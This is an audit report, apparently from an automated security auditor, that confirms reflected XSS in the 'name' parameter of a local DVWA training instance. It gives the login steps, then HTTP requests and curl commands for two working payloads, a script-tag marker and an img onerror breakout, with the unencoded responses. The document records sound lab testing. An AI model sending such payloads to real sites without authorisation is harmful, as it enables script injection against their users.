# H3 Independent Audit — Reflected XSS at `vulnerabilities/xss_r/`

**Hypothesis:** The `name` GET parameter at `vulnerabilities/xss_r/` is echoed into the page without encoding, enabling reflected XSS.  
**Class:** xss-reflected  
**Auditor method:** independent-subagent (own auth, own payloads, no verifier evidence consulted)  
**Target:** `http://localhost:4280` (DVWA, security=low)  
**Result:** **audited-confirmed**

## Setup (independent)

1. GET `http://localhost:4280/login.php` — extract `user_token` (single-quoted hidden field) and `PHPSESSID`.
2. POST login: `username=admin`, `password=password`, `Login=Login`, `user_token=<token>`.
3. Confirmed session: `index.php` shows `Username: admin`, `Security Level: low`.
4. Cookies used: `PHPSESSID=ievqee6hf07hc73gt8jpd87c93`, `security=low`.

## Reproduction A — script tag (primary)

**Request (own payload / marker):**

```http
GET /vulnerabilities/xss_r/?name=%3Cscript%3E%2F*AUDIT_H3_REFLECT_7c1e*%2F%3C%2Fscript%3E HTTP/1.1
Host: localhost:4280
Cookie: PHPSESSID=ievqee6hf07hc73gt8jpd87c93; security=low
```

Equivalent curl:

```bash
curl -s -b 'PHPSESSID=...; security=low' -G 'http://localhost:4280/vulnerabilities/xss_r/' \
  --data-urlencode 'name=<script>/*AUDIT_H3_REFLECT_7c1e*/</script>'
```

**Observed (HTTP 200):** Response body contains the payload **raw / unencoded** inside the page content:

```html
<pre>Hello <script>/*AUDIT_H3_REFLECT_7c1e*/</script></pre>
```

Success criteria met:

- Marker `AUDIT_H3_REFLECT_7c1e` present in HTML body.
- Surrounding angle brackets are **not** entity-encoded (`&lt;script&gt;` is absent).
- Browser would parse a live `<script>` element in the response DOM.

## Reproduction B — attribute breakout / event handler (secondary)

**Request:**

```bash
curl -s -b 'PHPSESSID=...; security=low' -G 'http://localhost:4280/vulnerabilities/xss_r/' \
  --data-urlencode 'name="><img src=x onerror=alert(1) data-audit=H3_IMG_xss>'
```

**Observed (HTTP 200):**

```html
<pre>Hello "><img src=x onerror=alert(1) data-audit=H3_IMG_xss></pre>
```

Again unencoded — confirms reflection is not limited to a single tag type.

## Endpoint / form context

Form at `vulnerabilities/xss_r/` (security=low):

```html
<form name="XSS" action="#" method="GET">
What's your name?
<input type="text" name="name">
<input type="submit" value="Submit">
</form>
```

Submitted `name` is reflected into a `<pre>Hello …</pre>` block with no HTML escaping.

## Verdict

**audited-confirmed.** Independently reproduced reflected XSS: the `name` GET parameter is reflected into HTML without encoding at `vulnerabilities/xss_r/` under security=low. Two distinct payload shapes both appear executable in the HTTP response body.
